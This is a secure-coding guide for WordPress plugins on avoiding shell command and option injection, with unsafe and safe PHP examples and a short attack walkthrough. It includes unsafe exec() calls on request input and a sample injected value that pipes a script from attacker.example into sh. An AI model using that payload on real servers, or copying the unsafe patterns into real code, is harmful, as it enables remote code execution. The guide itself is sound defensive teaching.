# Files: Shell Commands

**Prohibited**

- Shell commands built from input (`exec()`, `shell_exec()`, `system()`, `passthru()`, `proc_open()`, `popen()`, backticks).
- Letting the request supply the program, the operation, an option, a file path, or any other argument. It may only pick an allowlisted value, or an ID that the plugin resolves to a file.
- Relying on escaping alone. `escapeshellarg()` keeps a value in one argument, but the program still reads an argument that starts with `-` as an option.

**Required**

- Use a PHP or WordPress API when one does the job: `wp_get_image_editor()` for images, `ZipArchive` to create archives, the HTTP API instead of `curl`. Check that it still handles every input the program did: the image editor's `resize()` returns an error for an image smaller than the target size, so save that image without resizing it.
- When a feature must run an external program:
  - write the program's full path and the operation in the code;
  - pick every argument other than the file from an allowlist;
  - pass the file as a full path that the plugin builds from an ID the user is authorized for (such as an attachment ID), or that passed the FILE-3 check, never a path from the request. A full path cannot start with `-`. Add `--` before it only for a program that is confirmed to end its options there;
  - wrap each argument in `escapeshellarg()`, and refuse a path that contains non-ASCII bytes, because that function can drop multibyte characters, depending on the locale;
  - check that `exec()` exists before the call, because a host can disable it, then check the return code, and stop on failure.
- Before a browser request runs it, check a nonce and a capability on the target (IN-1).
- Do not rely on sanitizing. `escapeshellarg()` and `sanitize_text_field()` quote or clean a value; they do not make it safe as a command option. The control is an allowlist, a file the plugin resolved (FILE-3), or not running a program.

**Exceptions**

- A feature that cannot work without an external program, because no PHP or WordPress API does the job. Every rule above still applies, and the program still parses untrusted file content, so a flaw in it remains a risk. Name the reason in a code comment, and name the program in the readme, because the site's server must have it.

## Code

Shows: core's image editor replaces a shell command. `myplugin_storage_dir()` is a hypothetical helper that returns the plugin's folder in uploads (FILE-2).

```php
// Unsafe: `file=a.png; id` ends the convert command and runs a second one.
exec( 'convert ' . $_POST['file'] );

// Safe: no shell, and the file comes from an attachment the user may edit.
check_admin_referer( 'myplugin_convert' );
$attachment_id = absint( wp_unslash( $_POST['attachment_id'] ?? 0 ) );
if ( ! $attachment_id || ! current_user_can( 'edit_post', $attachment_id ) ) {
	wp_die( esc_html__( 'Operation not allowed.', 'myplugin' ), '', array( 'response' => 403 ) );
}
$file   = wp_attachment_is_image( $attachment_id ) ? (string) get_attached_file( $attachment_id ) : '';
$editor = wp_get_image_editor( $file );
$result = is_wp_error( $editor ) ? $editor : $editor->save( myplugin_storage_dir() . "/{$attachment_id}.jpg", 'image/jpeg' );
if ( is_wp_error( $result ) ) {
	wp_die( esc_html__( 'The image could not be converted.', 'myplugin' ), '', array( 'response' => 500 ) );
}
```

Shows: a program that must run gets a fixed command, an allowlisted option, and a file the plugin resolved.

```php
// Unsafe: escaped, but the request still names the file, and a value such as `-raw` is read as an option.
exec( 'pdftotext ' . escapeshellarg( wp_unslash( $_POST['file'] ?? '' ) ) . ' -', $output );

// Safe: pdftotext is needed because neither PHP nor WordPress can extract text from a PDF.
check_admin_referer( 'myplugin_extract_text' );
$attachment_id = absint( wp_unslash( $_POST['attachment_id'] ?? 0 ) );
if ( ! $attachment_id || ! current_user_can( 'edit_post', $attachment_id ) ) {
	wp_die( esc_html__( 'Operation not allowed.', 'myplugin' ), '', array( 'response' => 403 ) );
}
$layouts = array(
	'layout' => '-layout',
	'raw'    => '-raw',
);
$layout  = sanitize_key( wp_unslash( $_POST['layout'] ?? '' ) );
// realpath() returns an absolute local path or false, but the current directory for '', so is_file() is checked too.
$file = realpath( (string) get_attached_file( $attachment_id ) );
if ( ! isset( $layouts[ $layout ] ) || ! $file || ! is_file( $file ) || 'application/pdf' !== get_post_mime_type( $attachment_id ) ) {
	wp_die( esc_html__( 'Invalid request.', 'myplugin' ), '', array( 'response' => 400 ) );
}
// The size limit and the page limit (-l) reduce the memory and time that a large or hostile PDF can take.
if ( preg_match( '/[^\x00-\x7F]/', $file ) || filesize( $file ) > 10 * MB_IN_BYTES ) {
	wp_die( esc_html__( 'The file is larger than 10 MB, or its path has non-ASCII characters.', 'myplugin' ), '', array( 'response' => 400 ) );
}
// pdftotext stops reading options at `--`.
$command   = '/usr/bin/pdftotext -l 50 ' . escapeshellarg( $layouts[ $layout ] ) . ' -- ' . escapeshellarg( $file ) . ' -';
$output    = array();
$exit_code = 1;
if ( function_exists( 'exec' ) ) {
	// phpcs:ignore WordPress.PHP.DiscouragedPHPFunctions.system_calls_exec -- No PHP equivalent; fixed program, allowlisted option, plugin-resolved file.
	exec( $command, $output, $exit_code );
}
if ( 0 !== $exit_code ) {
	wp_die( esc_html__( 'The text could not be extracted.', 'myplugin' ), '', array( 'response' => 500 ) );
}
```

## Attack methodology

Command and option injection

Security bulletins:
- CWE-78, Improper Neutralization of Special Elements used in an OS Command (OS Command Injection)
- CWE-88, Improper Neutralization of Argument Delimiters in a Command (Argument Injection)
- OWASP A03:2021, Injection

- **Request value in the command string → second command → code execution.** The attacker sends `file=a.png; curl https://attacker.example/x | sh`. The shell runs `convert`, then the attacker's script, as the web server's user. Fix: use the WordPress API, or a fixed command with every argument escaped.
- **Escaped value that starts with `-` → injected option → file access or command execution.** Escaping stops the second command, but the program still obeys its own options. Some programs have options that run another program, such as `--use-compress-program` in GNU `tar`. Fix: allowlist every argument other than the file, and pass the full path of a file the plugin resolved.
